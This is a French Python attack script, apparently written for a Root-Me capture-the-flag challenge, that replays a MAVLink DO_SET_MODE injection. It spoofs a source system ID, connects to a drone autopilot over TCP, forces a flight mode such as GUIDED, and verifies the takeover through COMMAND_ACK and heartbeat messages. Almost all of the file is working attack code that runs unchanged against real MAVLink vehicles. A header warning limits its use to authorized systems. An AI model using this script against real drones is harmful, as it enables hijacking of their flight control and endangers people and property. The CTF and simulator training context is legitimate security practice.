#!/usr/bin/env python3
"""
attack_set_mode.py — Rejeu de l'injection MAVLink DO_SET_MODE.

Reproduit l'attaque observée dans la capture : un COMMAND_LONG contenant
MAV_CMD_DO_SET_MODE (176) est envoyé au drone pour forcer un changement de
mode de vol. L'attaquant d'origine se présentait avec le sysid 42 (au lieu
du 255 d'une vraie station sol) ; on rejoue cette identité à l'identique.

Usage typique (sandbox du challenge) :
    python3 attack_set_mode.py --host sandbox.armee-air-espace.challenges.root-me.pro

Entraînement hors ligne contre ArduPilot SITL :
    python3 attack_set_mode.py --host 127.0.0.1

AVERTISSEMENT : à n'utiliser que contre un système dont vous avez
l'autorisation explicite (CTF, banc de test, simulateur). Voir le README.
"""
import argparse
import sys

from pymavlink import mavutil

# Modes de vol ArduPlane (champ custom_mode). Le mode 15 = GUIDED est celui
# injecté dans la capture. Table utile pour varier l'attaque.
ARDUPLANE_MODES = {
    "MANUAL": 0, "CIRCLE": 1, "STABILIZE": 2, "TRAINING": 3, "ACRO": 4,
    "FBWA": 5, "FBWB": 6, "CRUISE": 7, "AUTOTUNE": 8, "AUTO": 10,
    "RTL": 11, "LOITER": 12, "GUIDED": 15, "QSTABILIZE": 17, "QLOITER": 19,
}


def parse_args():
    p = argparse.ArgumentParser(description="Rejeu MAVLink DO_SET_MODE")
    p.add_argument("--host", required=True, help="hôte cible (sans le port)")
    p.add_argument("--port", type=int, default=5760, help="port TCP (défaut 5760, ArduPilot SITL)")
    p.add_argument("--mode", default="GUIDED",
                   help="mode à forcer : nom ArduPlane (ex. GUIDED) ou numéro brut")
    p.add_argument("--target-system", type=int, default=1, help="sysid du drone (défaut 1)")
    p.add_argument("--target-component", type=int, default=1, help="compid de l'autopilote (défaut 1)")
    p.add_argument("--source-system", type=int, default=42,
                   help="sysid usurpé par l'attaquant (défaut 42, comme la capture)")
    p.add_argument("--source-component", type=int, default=1, help="compid émetteur (défaut 1)")
    p.add_argument("--timeout", type=float, default=5.0, help="délai d'attente des réponses (s)")
    return p.parse_args()


def resolve_mode(mode_arg):
    """Accepte un nom ('GUIDED') ou un numéro ('15')."""
    if mode_arg.isdigit():
        return int(mode_arg)
    name = mode_arg.upper()
    if name not in ARDUPLANE_MODES:
        sys.exit(f"[!] Mode inconnu : {mode_arg}. Connus : {', '.join(ARDUPLANE_MODES)}")
    return ARDUPLANE_MODES[name]


def main():
    args = parse_args()
    custom_mode = resolve_mode(args.mode)

    # 1. Connexion TCP, en se présentant comme l'intrus.
    conn_str = f"tcp:{args.host}:{args.port}"
    print(f"[*] Connexion à {conn_str} (source sysid {args.source_system})")
    conn = mavutil.mavlink_connection(
        conn_str,
        source_system=args.source_system,
        source_component=args.source_component,
    )

    # 2. Attendre un HEARTBEAT : confirme que la cible parle MAVLink et renseigne
    #    conn.target_system / conn.target_component.
    print("[*] Attente d'un HEARTBEAT...")
    hb = conn.wait_heartbeat(timeout=args.timeout)
    if hb is None:
        sys.exit("[!] Aucun HEARTBEAT reçu : cible injoignable ou muette.")
    print(f"[+] Cible vue : system={conn.target_system} component={conn.target_component}")

    # 3. Rejouer DO_SET_MODE.
    #    param1 = base_mode : MAV_MODE_FLAG_CUSTOM_MODE_ENABLED (1) pour utiliser custom_mode
    #    param2 = custom_mode : le mode ArduPilot voulu
    print(f"[*] Envoi DO_SET_MODE → mode custom {custom_mode}")
    conn.mav.command_long_send(
        args.target_system,
        args.target_component,
        mavutil.mavlink.MAV_CMD_DO_SET_MODE,
        0,                                            # confirmation
        mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,  # param1 = 1
        custom_mode,                                  # param2
        0, 0, 0, 0, 0,                                # param3..param7
    )

    # 4. Lire l'accusé de réception.
    ack = conn.recv_match(type="COMMAND_ACK", blocking=True, timeout=args.timeout)
    if ack is None:
        print("[!] Pas de COMMAND_ACK reçu dans le délai.")
    else:
        result = ack.result
        label = mavutil.mavlink.enums["MAV_RESULT"].get(result)
        label = label.name if label else str(result)
        flag = "+" if result == mavutil.mavlink.MAV_RESULT_ACCEPTED else "!"
        print(f"[{flag}] COMMAND_ACK : result={result} ({label})")

    # 5. Vérifier le changement d'état réel via le HEARTBEAT du drone.
    print("[*] Vérification du mode réel du drone...")
    import time
    deadline = time.time() + args.timeout
    while time.time() < deadline:
        msg = conn.recv_match(type="HEARTBEAT", blocking=True, timeout=args.timeout)
        if msg and msg.get_srcSystem() == args.target_system:
            ok = msg.custom_mode == custom_mode
            print(f"[{'+' if ok else '*'}] mode custom actuel = {msg.custom_mode}"
                  f"{' (OK)' if ok else ''}")
            break


if __name__ == "__main__":
    main()
